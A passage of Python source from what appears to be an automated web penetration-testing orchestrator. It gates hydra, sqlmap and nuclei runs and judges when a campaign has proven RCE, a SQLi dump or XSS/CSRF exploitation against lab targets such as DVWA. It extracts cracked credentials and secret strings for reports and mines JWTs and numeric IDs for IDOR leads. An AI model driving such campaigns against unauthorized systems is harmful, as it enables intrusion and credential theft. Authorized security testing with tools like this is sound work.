    if not isinstance(entry, dict):
        return False
    count = int(entry.get("count") or 0)
    if count < STUCK_LOOP_MAX_ATTEMPTS:
        return False
    prev = {str(t).lower() for t in (entry.get("tag_snapshot") or [])}
    now = _stuck_progress_tags(_finding_tags(state))
    # Stuck only while no *new* progress tags vs first snapshot of this streak.
    return not bool(now - prev)


def filter_recipes_skip_stuck(
    state: SessionState,
    recipes: list[dict[str, str]],
) -> list[dict[str, str]]:
    """Drop stuck endpoint recipes; stamp ``stuck_loop_skip`` notes (N6).

    Skip notes remain operator-visible under CONFIRM ALL — no YOLO mutate.
    """
    kept: list[dict[str, str]] = []
    for item in recipes:
        path = str(item.get("path") or "")
        param = str(item.get("param") or item.get("param_name") or "")
        vector = str(item.get("vector") or "")
        command = str(item.get("command") or "")
        auth_role = str(item.get("auth_role") or "")
        key = stuck_endpoint_key(
            path=path,
            param=param,
            vector=vector,
            command=command,
            auth_role=auth_role,
        )
        if endpoint_is_stuck(state, key):
            upsert_finding(
                state,
                tag="stuck_loop_skip",
                source="stuck_loop",
                note=(
                    f"skip {key} after {STUCK_LOOP_MAX_ATTEMPTS} attempts "
                    "with no new tags (CONFIRM ALL soft policy; mutate/advance)"
                ),
            )
            try:
                from blazar_core.attribution import stamp_attribution

                stamp_attribution(
                    state,
                    reason="stuck_loop_skip",
                    site="n6_stuck_loop",
                    command=command,
                    detail=key,
                )
            except Exception:  # noqa: BLE001 — measurement only
                pass
            continue
        kept.append(item)
    return kept


def _emit_jwt_idor_hypotheses(state: SessionState) -> None:
    """Evidence-gated jwt_candidate / idor_candidate (Track B Task 10 + N8.5).

    Mines findings blob, Cookie/Authorization-like notes, and adjacent-ID paths.
    """
    blob = " ".join(str(item.get("note", "")) for item in state.findings)
    if re.search(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+", blob):
        upsert_finding(
            state,
            tag="jwt_candidate",
            source="hypotheses",
            note="JWT-like token evidenced (inspect/alg claims = hypothesis)",
        )
    # N8.5: cookie / Authorization header scrape from header/body notes.
    if re.search(
        r"(?i)(?:authorization:\s*bearer\s+eyJ|cookie:[^\n]*eyJ|"
        r"set-cookie:[^\n]*eyJ|access_token=eyJ|id_token=eyJ)",
        blob,
    ):
        upsert_finding(
            state,
            tag="jwt_candidate",
            source="jwt_header_scrape",
            note="JWT in Cookie/Authorization/Set-Cookie (CONFIRM inspect — decode≠ATO)",
        )
    if re.search(
        r"(?i)(?:userId|accountId|orderId)=\d+",
        blob,
    ) or re.search(r"(?i)/api/users/\d+", blob):
        upsert_finding(
            state,
            tag="idor_candidate",
            source="hypotheses",
            note="numeric object-id params evidenced (adjacent-id CONFIRM)",
        )
    # N8.5: adjacent-ID mining from HTML/JSON-ish finding notes.
    if re.search(
        r"(?i)(?:href|src|action)=['\"][^'\"]*(?:userId|accountId|orderId|user_id)=\d+",
        blob,
    ) or re.search(r'(?i)"(?:userId|accountId|orderId)"\s*:\s*\d+', blob):
        upsert_finding(
            state,
            tag="idor_candidate",
            source="adjacent_id_mine",
            note="adjacent numeric object ids mined from links/JSON (CONFIRM)",
        )




def _record_access_proof(
    state: SessionState,
    *,
    source: str,
    note: str,
    signal_only: bool = False,
) -> None:
    """Append Stage 2 success tags — ``access_proof`` only with unified oracle (U1).

    Bridge ``stamp_finding`` and runtime parsers share ``note_qualifies_as_access_proof``.
    Without an oracle, stamps ``exploit_signal`` only (never false Access).
    """
    _access_oracle_record(
        state,
        source=source,
        note=note,
        signal_only=signal_only,
        upsert_finding_fn=upsert_finding,
    )

def dead_content_paths(state: SessionState) -> set[str]:
    """Paths known 404 / dead from whatweb or path_404 findings."""
    dead: set[str] = set()
    for item in state.findings:
        tag = str(item.get("tag", "")).strip().lower()
        note = str(item.get("note", "")).strip()
        if tag != "path_404":
            continue
        for part in re.split(r"\s*,\s*", note):
            bare = _normalize_content_path(part) or part.strip()
            if bare.startswith("/"):
                dead.add(bare.lower())
    return dead


def path_is_dead(state: SessionState, path: str) -> bool:
    bare = (_normalize_content_path(path) or path or "").strip().lower()
    return bool(bare) and bare in dead_content_paths(state)


def mark_path_404(state: SessionState, path: str, *, source: str = "whatweb") -> None:
    """Record a confirmed-404 path so nuclei/path probes skip it."""
    bare = _normalize_content_path(path) or (path or "").strip()
    if not bare.startswith("/"):
        return
    existing = _finding_note(state, "path_404")
    parts = [p.strip() for p in existing.split(",") if p.strip()] if existing else []
    if bare.lower() not in {p.lower() for p in parts}:
        parts.append(bare)
    upsert_finding(
        state,
        tag="path_404",
        source=source,
        note=", ".join(parts[:24]),
    )


def _path_match_key(path: str) -> str:
    """Lowercase path key; ignore a trailing slash except for ``/``."""
    bare = (_normalize_content_path(path) or (path or "").strip()).lower()
    if len(bare) > 1:
        bare = bare.rstrip("/")
    return bare

def _locator_token_in(blob: str, token: str) -> bool:
    """True when ``token`` is a whole locator field, not a path prefix."""
    if not token:
        return False
    return (
        re.search(
            rf"(?:^|[\s]){re.escape(token)}(?:$|[\s:])",
            blob or "",
            re.MULTILINE,
        )
        is not None
    )

def _hydra_command_host(command: str) -> str:
    """Target host token from a hydra argv (empty if it cannot be parsed)."""
    text = command or ""
    ssh = re.search(r"(?i)ssh://(?:[^@/\s]+@)?([^/\s:]+)", text)
    if ssh:
        return ssh.group(1).lower()
    http = re.search(
        r"(?i)(?:^|\s)([a-z0-9._-]+|\d{1,3}(?:\.\d{1,3}){3})\s+"
        r"https?-(?:post-form|get-form|get|head)\b",
        text,
    )
    if http:
        return http.group(1).lower()
    return ""

def _hydra_command_path(command: str) -> str:
    """Auth path embedded in a hydra http-form / http-get argv (empty if none)."""
    text = command or ""
    form = re.search(
        r'(?i)https?(?:-get|-post|-head)?-form\s+"([^"]+)"',
        text,
    ) or re.search(
        r"(?i)https?(?:-get|-post|-head)?-form\s+(\S+)",
        text,
    )
    if form:
        raw = form.group(1).split(":", 1)[0]
        return _path_match_key(raw)
    got = re.search(
        r'(?i)https?-(?:get|head)\s+"([^"]+)"',
        text,
    ) or re.search(
        r"(?i)https?-(?:get|head)\s+(\S+)",
        text,
    )
    if got:
        return _path_match_key(got.group(1))
    return ""

def _hydra_target_locator(command: str) -> str:
    """Stable ``host=`` / ``path=`` token for access_proof notes."""
    parts: list[str] = []
    host = _hydra_command_host(command)
    path = _hydra_command_path(command)
    if host:
        parts.append(f"host={host}")
    if path:
        parts.append(f"path={path}")
    return " ".join(parts)

def _hydra_route_matches_command(route: Mapping[str, Any], command: str) -> bool:
    """True when this hydra argv is the same host+path+module family as ``route``.

    Wordlist / ``-s`` differences still match. A different login path or host
    must not — one successful hydra run is not proof for every form on the host.
    """
    vector = str(route.get("vector", "")).lower()
    lowered = (command or "").lower()
    cmd_host = _hydra_command_host(command)
    route_host = str(route.get("host", "")).strip().lower().split(":")[0]
    if route_host and cmd_host and route_host != cmd_host:
        return False
    if vector == "ssh_auth" and "ssh://" in lowered:
        return bool(route_host and cmd_host and route_host == cmd_host)
    cmd_path = _hydra_command_path(command)
    route_path = _path_match_key(str(route.get("path", "/") or "/"))
    if vector == "form_auth" and "http-post-form" in lowered:
        return bool(cmd_path) and cmd_path == route_path
    if vector == "basic_auth" and any(
        token in lowered for token in ("http-get", "https-get", "http-head", "https-head")
    ):
        return bool(cmd_path) and cmd_path == route_path
    return False

def _text_has_wordpress_evidence(text: str) -> bool:
    """True when a note/blob contains WordPress markers (not lab path ghosts)."""
    low = (text or "").lower()
    if not low:
        return False
    tokens = (
        "wordpress",
        "wp-content",
        "wp-includes",
        "wp-login",
        "wp-admin",
        "metagenerator[wordpress",
        "cms=wordpress",
    )
    return any(tok in low for tok in tokens)

def _session_has_wordpress_evidence(state: SessionState) -> bool:
    """WordPress evidenced anywhere in fingerprints / paths / findings.

    Sticky ``app_class_wordpress`` alone is insufficient when live Next.js
    fingerprint rejects WordPress (omegascans-class misclass).
    N51: path_404 on /wp-login.php + member-gate without WP chrome also rejects.
    """
    try:
        from blazar_core.app_class import (
            live_fingerprint_rejects_wordpress,
            session_fingerprint_blob,
            wordpress_dead_probe_rejects,
        )

        if wordpress_dead_probe_rejects(state):
            return False
        if live_fingerprint_rejects_wordpress(
            session_fingerprint_blob(state), state=state
        ):
            # Path/body WP tokens still count; sticky class tags do not.
            for item in state.findings:
                tag = str(item.get("tag", "")).lower()
                if tag in {"app_class", "app_class_wordpress", "path_404"}:
                    continue
                if _text_has_wordpress_evidence(str(item.get("note", ""))):
                    return True
            return False
    except Exception:  # noqa: BLE001
        pass
    if _text_has_wordpress_evidence(_session_fingerprint_blob(state)):
        return True
    tags = _finding_tags(state)
    if "app_class_wordpress" in tags:
        return True
    for item in state.findings:
        if _text_has_wordpress_evidence(str(item.get("note", ""))):
            return True
        if _text_has_wordpress_evidence(str(item.get("tag", ""))):
            return True
    return False

def sqlmap_url_is_redirectish_only(url: str) -> bool:
    """True when query params look like login redirect wolves (redirect_to=/next=/…).

    Used to refuse sqlmap on WordPress ``wp-login.php?redirect_to=`` without a
    real injection hypothesis.
    """
    text = (url or "").strip()
    if not text or "?" not in text:
        return False
    if sqlmap_url_has_injection_param(text):
        return False
    return bool(_SQLMAP_REDIRECTISH_PARAM_RE.search(text))

def sqlmap_url_has_injection_param(url: str) -> bool:
    """True when URL query has an injection-ish param (id=/cat=/…), not redirect_to=."""
    text = (url or "").strip()
    if not text or "?" not in text:
        return False
    return bool(_SQLMAP_INJECTION_PARAM_RE.search(text))

def sqlmap_hypothesis_is_actionable(state: SessionState) -> bool:
    """True when session has a real SQLi hypothesis URL (not redirect_to= only)."""
    tags = _finding_tags(state)
    if tags & {
        "sqli",
        "sql_injection",
        "error_based_sqli",
        "blind_sqli",
        "sqli_dumped",
        "sqli_confirmed",
        "sqli_attack_done",
    }:
        return True
    for item in state.findings:
        tag = str(item.get("tag", "")).lower()
        note = str(item.get("note", ""))
        low_note = note.lower()
        if tag not in {
            "sqlmap_hypothesis",
            "sqli",
            "sql_injection",
            "injection",
        } and "sqli" not in low_note and "sql injection" not in low_note:
            continue
        match = re.search(r"https?://[^\s\"']+", note, re.IGNORECASE)
        if match:
            url = match.group(0)
            if sqlmap_url_is_redirectish_only(url):
                continue
            if sqlmap_url_has_injection_param(url) or (
                "?" in url and not sqlmap_url_is_redirectish_only(url)
            ):
                return True
            continue
        if tag == "sqlmap_hypothesis" and any(
            tok in low_note
            for tok in ("vulnerabilit", "sqli", "?id=", "filter?category", "/user/")
        ):
            return True
    return False

def extract_proven_credentials(state: SessionState) -> tuple[str, str] | None:
    """Return (user, password) from session findings when login/hydra proved them.

    Prefer explicit ``proven_credentials`` / hydra ``login=… password=…`` notes.
    Used by Access briefing (reports may show raw secrets; memory.jsonl stays redacted).
    """
    note = _finding_note(state, "proven_credentials") or ""
    m = re.search(r"(?i)login=(\S+)\s+password=(\S+)", note)
    if m:
        return m.group(1), m.group(2)
    for item in state.findings:
        tag = str(item.get("tag", "")).lower()
        text = str(item.get("note", ""))
        if tag not in {
            "proven_credentials",
            "access_proof",
            "admin_access_proven",
            "auth_access_proof",
            "mysql_creds",
        }:
            continue
        m = re.search(r"(?i)login=(\S+)\s+password=(\S+)", text)
        if m:
            return m.group(1), m.group(2)
        m = re.search(
            r"(?i)user=['\"]?([^'\"\s]+)['\"]?\s+password=['\"]?([^'\"\s]+)['\"]?",
            text,
        )
        if m:
            return m.group(1), m.group(2)
    basic = str(getattr(state, "http_basic", "") or "").strip()
    if basic and ":" in basic:
        user, _, password = basic.partition(":")
        if user and password:
            return user, password
    return None

def extract_proven_secret_snippet(state: SessionState) -> str:
    """Connection string / dump secret text already stamped on findings."""
    for tag in ("secret_material", "data_exfil", "lfi_proven", "sqli_dumped", "access_proof"):
        note = _finding_note(state, tag) or ""
        if not note:
            continue
        # Prefer explicit secret: / Connection string: prefixes.
        m = re.search(
            r"(?i)(?:secret|connection\s*string)\s*[:=]\s*(.+)$",
            note,
        )
        if m:
            return m.group(1).strip()[:360]
        if any(
            tok in note.lower()
            for tok in ("provider=", "pwd=", "password=", "connectionstring")
        ):
            # Strip leading "LFI secret from …:" wrappers when present.
            m2 = re.search(r"(?i)(?:secret from [^:]+:\s*)(.+)$", note)
            return (m2.group(1) if m2 else note).strip()[:360]
    return ""

def _high_value_campaign_complete_inner(state: SessionState) -> bool:
    """Inner HV check (see ``high_value_campaign_complete``)."""
    tags = _finding_tags(state)
    auth_ok = bool(
        tags
        & {
            "auth_proven",
            "auth_access_proof",
            "hydra_form_done",
            "hydra_basic_done",
            "admin_access_proven",
        }
    ) or any(
        str(item.get("tag", "")).lower() == "access_proof"
        and any(
            tok in str(item.get("note", "")).lower()
            for tok in ("hydra", "login", "credential", "admin access", "authenticated")
        )
        # Do not treat "unauthenticated …" Redis/info notes as auth proof.
        and "unauthenticated" not in str(item.get("note", "")).lower()
        for item in state.findings
    )
    # Exploit-proven only for module/generic depth — probe ``*_tested`` is not enough.
    xss_ok = bool(tags & {"xss_exploited", "xss_confirmed"})
    csrf_ok = bool(tags & {"csrf_exploited", "csrf_confirmed"})
    sql_ok = bool(
        tags
        & {
            "sqlmap_done",
            "sqlmap_negative",
            "sqlmap_inconclusive",
            "sqli_dumped",
        }
    )
    # Failed blazar-attack sqli alone must NOT complete while a dump path remains
    # (hypothesis or open sqli/sqlmap route) — chase sqlmap --dump.
    if not sql_ok and "sqli_attack_done" in tags:
        dump_path_open = "sqlmap_hypothesis" in tags or any(
            str(r.get("vector", "")).lower() == "sqli"
            and str(r.get("status", "")).lower() == "open"
            for r in state.routes
        )
        if not dump_path_open:
            sql_ok = True
    # Full offensive tree: RCE counts only with proof, not attempt stamps.
    offensive_depth = bool(tags & {"cmdi_rce", "webshell_rce", "rce_proof"})
    ssrf_ok = bool(tags & {"ssrf_exploited"})
    impact_ok = bool(
        tags
        & {
            "xss_exploited",
            "ssrf_exploited",
            "cmdi_rce",
            "webshell_rce",
            "rce_proof",
            "csrf_exploited",
            "sqli_dumped",
            "xxe_exploited",
        }
    )
    cls = infer_app_class(state)
    access_ok = bool(tags & {"admin_access_proven"}) or offensive_depth

    def _open_confirm_recipes() -> bool:
        # Prefer session assets so empty approved_targets still sees login→LFI trees.
        asset_targets: list[str] = []
        for asset in state.assets:
            if not isinstance(asset, dict):
                continue
            host = str(
                asset.get("name") or asset.get("host") or asset.get("url") or ""
            ).strip()
            if host:
                asset_targets.append(host)
        for item in state.findings:
            note = str(item.get("note", ""))
            if "http://" in note or "https://" in note:
                m = re.search(r"https?://[^\s,;]+", note)
                if m:
                    asset_targets.append(m.group(0).rstrip(").,]'\""))
        approved_for_recipes = asset_targets[:4] or ["http://127.0.0.1/"]
        for item in exploit_path_recipes(
            state, approved_targets=approved_for_recipes, limit=12
        ):
            tool = str(item.get("tool", "")).lower()
            if tool and tool != "nuclei" and item.get("gate") == "confirm":
                cmd = str(item.get("command", "")).strip()
                if cmd:
                    return True
        return False

    # DVWA: require admin/RCE + XSS + CSRF + SQL depth (exploit tags, not probes).
    if cls == "dvwa":
        if access_ok and sql_ok and xss_ok and csrf_ok:
            return True
        return False
    # GraphQL / REST: require RCE/dump/xxe impact — hydra alone is not enough.
    if cls in {"graphql", "rest_api"}:
        if offensive_depth or ssrf_ok or "sqli_dumped" in tags or "xxe_exploited" in tags:
            return True
        if impact_ok and not _open_confirm_recipes():
            return True
        return False
    # Classic ASP / ASP.NET: login alone is not done while LFI/SQLi/XSS recipes open.
    if cls in {"asp_classic", "asp_net"}:
        depth = bool(
            tags
            & {
                "lfi_proven",
                "data_exfil",
                "sqli_dumped",
                "sqli_confirmed",
                "xss_exploited",
                "xss_confirmed",
                "secret_material",
            }
        )
        if (access_ok or depth) and not _open_confirm_recipes():
            return True
        return False
    # Docker labs: require access/impact AND drained confirm recipes (N2).
    if cls in {
        "bwapp",
        "juice_shop",
        "sqli_labs",
        "xvwa",
        "mutillidae",
        "bodgeit",
        "crapi",
        "webgoat",
    }:
        if (access_ok or impact_ok or offensive_depth) and not _open_confirm_recipes():
            return True
        return False
    # Seeded DVWA-like XSS+CSRF+SQLi paths without class stamp.
    needs_modules = bool(
        tags & {"sqlmap_hypothesis", "xss_candidate"}
        or any(
            "csrf" in (e.get("path") or "").lower() or "xss" in (e.get("path") or "").lower()
            for e in extract_session_paths(state)
        )
    )
    if needs_modules and cls not in {"generic", "", "redis"}:
        if access_ok and sql_ok and xss_ok and csrf_ok:
            return True
        return False
    # Redis focus: redis-info alone is NOT complete — still need KEYS dump and/or
    # network Redis nuclei (Lua/RCE-class templates use host:6379).
    if cls == "redis" or "redis_service" in tags or "redis_info_done" in tags:
        if "redis_dump" not in tags:
            return False
        if "nuclei_hits" not in tags and "redis_rce" not in tags:
            return False
        return True
    # Generic / unknown-app: complete on real impact OR honest recipe exhaustion.
    # Debugger fingerprint alone never completes. Prefer draining open recipes
    # when impact is soft (XSS alone) so auto-finish can still chase dump/RCE.
    if (impact_ok or offensive_depth) and not _open_confirm_recipes():
        return True
    if impact_ok or offensive_depth:
        # Hard RCE/dump still completes even if pad recipes remain.
        if offensive_depth or "sqli_dumped" in tags or "ssrf_exploited" in tags:
            return True
        return False
    if _open_confirm_recipes():
        return False
    # Exhausted confirm recipes with auth — honest stop (no soft debug complete).
    if auth_ok:
        return True
    # U1: exploit_signal alone (e.g. searchsploit -x / fingerprint) never completes.
    return bool(tags & {"access_proof"}) and not _open_confirm_recipes()

def high_value_campaign_complete(state: SessionState) -> bool:
    """True when high-value Stage 2 depth is proven (or honestly exhausted).

    Used to stop Stage 2 path-nuclei spam and emit the assessment sitrep early.
    Module labs (DVWA / GraphQL / REST) require real access + exploit tags —
    ``*_tested`` / debugger fingerprints alone do **not** complete.
    Attempt-only ``*_attack_done`` tags do **not** satisfy auth/RCE/XSS/CSRF.
    """
    # Guard: exploit_path_recipes → should_propose_path_nuclei → this function.
    if getattr(state, "_hv_complete_guard", False):
        return False
    setattr(state, "_hv_complete_guard", True)
    try:
        return _high_value_campaign_complete_inner(state)
    finally:
        setattr(state, "_hv_complete_guard", False)


def should_propose_path_nuclei(state: SessionState) -> bool:
    """Shared gate: path-targeted nuclei after host nuclei / HV tree is done."""
    if high_value_campaign_complete(state):
        return False
    if "nuclei" in gated_tools_already_run(state):
        return False
    path_nuclei_runs = sum(
        1
        for cmd in state.executed_commands
        if command_binary(cmd) == "nuclei" and "://" in (cmd or "")
    )
    if path_nuclei_runs >= 1:
        return False
    return True


def format_confirmed_findings_sitrep(state: SessionState) -> str:
    """Operator-facing Confirmed findings block (CSRF/XSS/auth/SQLi)."""
    tags = _finding_tags(state)
    lines = ["Confirmed findings (sitrep — evidence; raw secrets allowed):"]
    bullets: list[str] = []

    auth_notes = [
        str(item.get("note", "")).strip()
        for item in state.findings
        if str(item.get("tag", "")).lower()
        in {"auth_access_proof", "auth_proven", "admin_access_proven"}
        and str(item.get("note", "")).strip()
    ]
    if not auth_notes and ("hydra_form_done" in tags or "login_attack_done" in tags):
        for item in state.findings:
            if str(item.get("tag", "")).lower() != "access_proof":
                continue
            note = str(item.get("note", "")).strip()
            if any(
                tok in note.lower()
                for tok in ("hydra", "auth", "login", "credential", "admin access")
            ):
                auth_notes.append(note)
    if auth_notes:
        bullets.append(f"Auth: {auth_notes[0][:200]}")

    xss_notes = [
        str(item.get("note", "")).strip()
        for item in state.findings
        if str(item.get("tag", "")).lower() in {"xss_confirmed", "xss_exploited"}
        and str(item.get("note", "")).strip()
    ]
    if not xss_notes:
        for item in state.findings:
            if str(item.get("tag", "")).lower() != "access_proof":
                continue
            note = str(item.get("note", "")).strip()
            if "xss" in note.lower() or "reflected" in note.lower():
                xss_notes.append(note)
    if xss_notes:
        bullets.append(f"XSS: {xss_notes[0][:200]}")
    elif "xss_tested" in tags:
        bullets.append("XSS: probed (no confirmed reflection)")

    csrf_notes = [
        str(item.get("note", "")).strip()
        for item in state.findings
        if str(item.get("tag", "")).lower() in {"csrf_confirmed", "csrf_exploited"}
        and str(item.get("note", "")).strip()
    ]
    if not csrf_notes:
        for item in state.findings:
            if str(item.get("tag", "")).lower() != "access_proof":
                continue
            note = str(item.get("note", "")).strip()
            if "csrf" in note.lower():
                csrf_notes.append(note)
    for route in state.routes:
        if str(route.get("vector", "")).lower() == "csrf" and str(route.get("status", "")).lower() == "proven":
            csrf_notes.append(
                f"CSRF surface on {route.get('path')} via {route.get('tool')}"
            )
    if csrf_notes:
        bullets.append(f"CSRF: {csrf_notes[0][:200]}")
    elif "csrf_tested" in tags:
        bullets.append("CSRF: probed (token present or no form)")

    if "sqli_dumped" in tags or "sqli_confirmed" in tags:
        note = (
            _finding_note(state, "sqli_dumped")
            or _finding_note(state, "data_exfil")
            or _finding_note(state, "sqli_confirmed")
            or "SQLi dump / injectable parameter confirmed"
        )
        # Never mis-label CMDi/RCE notes as SQLi.
        if not any(
            tok in note.lower() for tok in ("cmdi", "command injection", "webshell", "rce output")
        ):
            bullets.append(f"SQLi: {note[:200]}")
        elif "sqli_dumped" in tags and "user" in note.lower():
            bullets.append(f"SQLi: {note[:200]}")
    elif any(
        str(i.get("tag", "")).lower() == "access_proof"
        and (
            "sqlmap" in str(i.get("note", "")).lower()
            or "sqli dump" in str(i.get("note", "")).lower()
            or "union select" in str(i.get("note", "")).lower()
        )
        for i in state.findings
    ):
        note = next(
            (
                str(i.get("note", "")).strip()
                for i in state.findings
                if str(i.get("tag", "")).lower() == "access_proof"
                and (
                    "sqlmap" in str(i.get("note", "")).lower()
                    or "sqli dump" in str(i.get("note", "")).lower()
                )
            ),
            "sqlmap confirmed injectable parameter",
        )
        bullets.append(f"SQLi: {note[:200]}")
    elif "sqlmap_inconclusive" in tags:
        bullets.append(
            "SQLi: inconclusive (timeout/truncated) — re-run with higher SQLMAP_TIMEOUT"
        )
    elif "sqlmap_negative" in tags:
        bullets.append("SQLi: sqlmap completed without confirmed injection")
    elif "sqlmap_tested" in tags or "sqlmap_done" in tags or "sqli_attack_done" in tags:
        bullets.append("SQLi: attempted — no dump yet (see open routes / sqlmap)")

    if "cmdi_rce" in tags or "webshell_rce" in tags or "rce_proof" in tags:
        rce_note = (
            _finding_note(state, "rce_proof")
            or _finding_note(state, "cmdi_rce")
            or _finding_note(state, "webshell_rce")
            or "RCE proven"
        )
        bullets.append(f"RCE: {rce_note[:200]}")
    if "webshell_path" in tags:
        bullets.append(f"Webshell: {_finding_note(state, 'webshell_path')[:160]}")

    # Nuclei: never list fingerprint/version hits as confirmed RCE.
    fp_note = _finding_note(state, "nuclei_fingerprint")
    nuclei_raw = _finding_note(state, "nuclei_hits") or ""
    if fp_note:
        bullets.append(
            "Nuclei fingerprint/version (not confirmed RCE): " + fp_note[:180]
        )
    if nuclei_raw:
        hit_lines = [h.strip() for h in nuclei_raw.split(";") if h.strip()]
        _, others = _partition_nuclei_hits(hit_lines)
        if others:
            low_conf = "/phpinfo.php/" in " ".join(others).lower() and (
                "wp-content" in " ".join(others).lower()
                or "vendor/" in " ".join(others).lower()
            )
            joined = "; ".join(others)[:180]
            if low_conf:
                bullets.append(
                    "Nuclei (low-confidence path-append noise): " + joined
                )
            elif "rce_proof" in tags and any(
                "nuclei" in str(i.get("note", "")).lower()
                for i in state.findings
                if str(i.get("tag", "")).lower() == "rce_proof"
            ):
                bullets.append("Nuclei (RCE oracle): " + joined)
            else:
                bullets.append(
                    "Nuclei template match (unconfirmed without oracle): " + joined
                )
        elif not fp_note:
            low_conf = "/phpinfo.php/" in nuclei_raw.lower() and (
                "wp-content" in nuclei_raw.lower() or "vendor/" in nuclei_raw.lower()
            )
            prefix = (
                "Nuclei (low-confidence path-append noise): "
                if low_conf
                else "Nuclei template match (unconfirmed without oracle): "
            )
            bullets.append(prefix + nuclei_raw[:180])

    if not bullets:
        lines.append("- (none yet — continue CONFIRM-gated Stage 2)")
    else:
        for b in bullets[:8]:
            lines.append(f"- {b}")
    return "\n".join(lines)


def gated_tools_already_run(state: SessionState) -> set[str]:
    """Binaries that already executed (or have *_done / satisfies tags).

    ``content_discovery_done`` / ``content_paths`` alone do **not** mark both
    gobuster and feroxbuster complete — only the binary named in the finding
    note or present in ``executed_commands`` counts.
    """
    done: set[str] = set()
    tags = _finding_tags(state)
    tag_to_tools = {
        "nuclei_done": {"nuclei"},
        "nuclei_empty": {"nuclei"},
        "nuclei_hits": {"nuclei"},
        "nikto_done": {"nikto"},
        "nikto_hits": {"nikto"},
        "tls_review": {"sslscan"},
        "sslscan_done": {"sslscan"},
        "testssl_done": {"testssl.sh"},
        "zap_done": {"zaproxy"},
        "zap_alerts": {"zaproxy"},
        "zap_full_done": {"zaproxy"},
        "wpscan_done": {"wpscan"},
        "wpscan_hits": {"wpscan"},
    }
    for tag, tools in tag_to_tools.items():
        if tag in tags:
            done |= tools
    for item in state.findings:
        tag = str(item.get("tag", "")).strip().lower()
        note = str(item.get("note", "")).strip().lower()
        if tag != "content_discovery_done":
            continue
        if "feroxbuster" in note or note.startswith("ferox "):
            done.add("feroxbuster")
        elif "gobuster" in note:
            done.add("gobuster")
    for cmd in state.executed_commands:
        binary = command_binary(cmd)
        if binary in _GATED_BINARY_NAMES or binary in {"testssl", "testssl.sh"}:
            done.add("testssl.sh" if binary == "testssl" else binary)
    return done


def load_tool_catalog() -> list[dict[str, Any]]:
    global _TOOL_CATALOG_CACHE
    if _TOOL_CATALOG_CACHE is not None:
        return _TOOL_CATALOG_CACHE
    if not TOOL_CATALOG_PATH.exists():
        _TOOL_CATALOG_CACHE = []
        return _TOOL_CATALOG_CACHE
    raw = json.loads(TOOL_CATALOG_PATH.read_text(encoding="utf-8"))
    _TOOL_CATALOG_CACHE = raw if isinstance(raw, list) else []
    return _TOOL_CATALOG_CACHE


def load_tool_recipes() -> dict[str, Any]:
    global _TOOL_RECIPES_CACHE
    if _TOOL_RECIPES_CACHE is not None:
        return _TOOL_RECIPES_CACHE
    if not TOOL_RECIPES_PATH.exists():
        _TOOL_RECIPES_CACHE = {}
        return _TOOL_RECIPES_CACHE
    raw = json.loads(TOOL_RECIPES_PATH.read_text(encoding="utf-8"))
    _TOOL_RECIPES_CACHE = raw if isinstance(raw, dict) else {}
    return _TOOL_RECIPES_CACHE


def tool_binary_available(name: str, *, refresh: bool = False) -> bool:
    """Return whether a gated/helper binary is on PATH (cached which-style lookup)."""
    key = (name or "").strip()
    if not key:
        return False
    if key == "blazar-probe":
        _TOOL_AVAIL_CACHE[key] = True
        return True
    if key == "blazar-attack":
        _TOOL_AVAIL_CACHE[key] = True
        return True
    if key == "blazar-egress":
        _TOOL_AVAIL_CACHE[key] = True
        return True
    if key == "anonsurf":
        found = (
            shutil.which("anonsurf") is not None
            or os.path.isfile("/usr/bin/anonsurf.orig")
        )
        _TOOL_AVAIL_CACHE[key] = found
        return found
    if key == "blazar-headers":
        # In-process wrapper; needs curl on PATH for the actual fetch.
        found = shutil.which("curl") is not None
        _TOOL_AVAIL_CACHE[key] = found
        return found
    if key == "blazar-surface":
        # N9 in-process surface dig / soft404; needs curl for GET fetches.
        found = shutil.which("curl") is not None
        _TOOL_AVAIL_CACHE[key] = found
        return found
    if not refresh and key in _TOOL_AVAIL_CACHE:
        return _TOOL_AVAIL_CACHE[key]
    # Alias: "zap" → packaged zaproxy / zap.sh.
    if key in {"zap", "owasp-zap", "owasp_zap"}:
        found = resolve_zap_binary() is not None
        _TOOL_AVAIL_CACHE[key] = found
        return found
    # testssl.sh may live outside PATH; also probe common install locations.
    found = shutil.which(key) is not None
    if not found and key in {"testssl.sh", "testssl"}:
        for candidate in (
            "/usr/bin/testssl.sh",
            "/usr/local/bin/testssl.sh",
            "/opt/testssl.sh/testssl.sh",
            str(Path.home() / "testssl.sh" / "testssl.sh"),
        ):
            if Path(candidate).is_file() and os.access(candidate, os.X_OK):
                found = True
                break
    if not found and key in {"zaproxy", "zap.sh"}:
        found = resolve_zap_binary() is not None
    _TOOL_AVAIL_CACHE[key] = found
    return found


def refresh_tool_availability(names: Iterable[str] | None = None) -> dict[str, bool]:
    targets = list(names) if names is not None else list(_GATED_BINARY_NAMES)
    return {name: tool_binary_available(name, refresh=True) for name in targets}


def catalog_example_argv(tool: str) -> str:
    name = (tool or "").strip().lower()
    for entry in load_tool_catalog():
        if str(entry.get("name", "")).strip().lower() == name:
            return str(entry.get("example_argv") or "").strip()
    recipes = load_tool_recipes()
    if name in recipes:
        return str(recipes[name].get("example_argv") or "").strip()
    return ""


def observed_open_port_numbers(state: SessionState) -> set[str]:
    ports: set[str] = set()
    for item in state.findings:
        tag = str(item.get("tag", "")).strip().lower()
        if tag not in {"open_ports", "ports", "tls_ports", "service_versions"}:
            continue
        note = str(item.get("note", ""))
        for match in re.finditer(r"\b(\d{1,5})/(?:tcp|udp)\b", note, re.IGNORECASE):
            ports.add(match.group(1))
        # tls_ports notes sometimes list bare numbers.
        if tag == "tls_ports":
            for match in re.finditer(r"\b(\d{2,5})\b", note):
                ports.add(match.group(1))
    return ports


def _prefer_https(state: SessionState) -> bool:
    tags = _finding_tags(state)
    if "tls_ports" in tags or "tls_review" in tags or "https_fingerprint" in tags:
        return True
    return "443" in observed_open_port_numbers(state)


def _authority_host_port(authority: str) -> tuple[str, str]:
    """Split ``host`` or ``host:port`` into (host, port)."""
    text = (authority or "").strip()
    if not text:
        return "", ""
    if text.startswith("[") and "]" in text:
        host = text[1 : text.index("]")].strip()
        rest = text[text.index("]") + 1 :]
        port = rest[1:] if rest.startswith(":") and rest[1:].isdigit() else ""
        return host, port
    if text.count(":") == 1:
        host, _, port = text.partition(":")
        if port.isdigit():
            return host.strip(), port
    return text, ""


def _recipe_command(
    recipe_id: str,
    host: str,
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    recipes = load_tool_recipes()
    recipe = recipes.get(recipe_id)
    if not isinstance(recipe, dict):
        return None
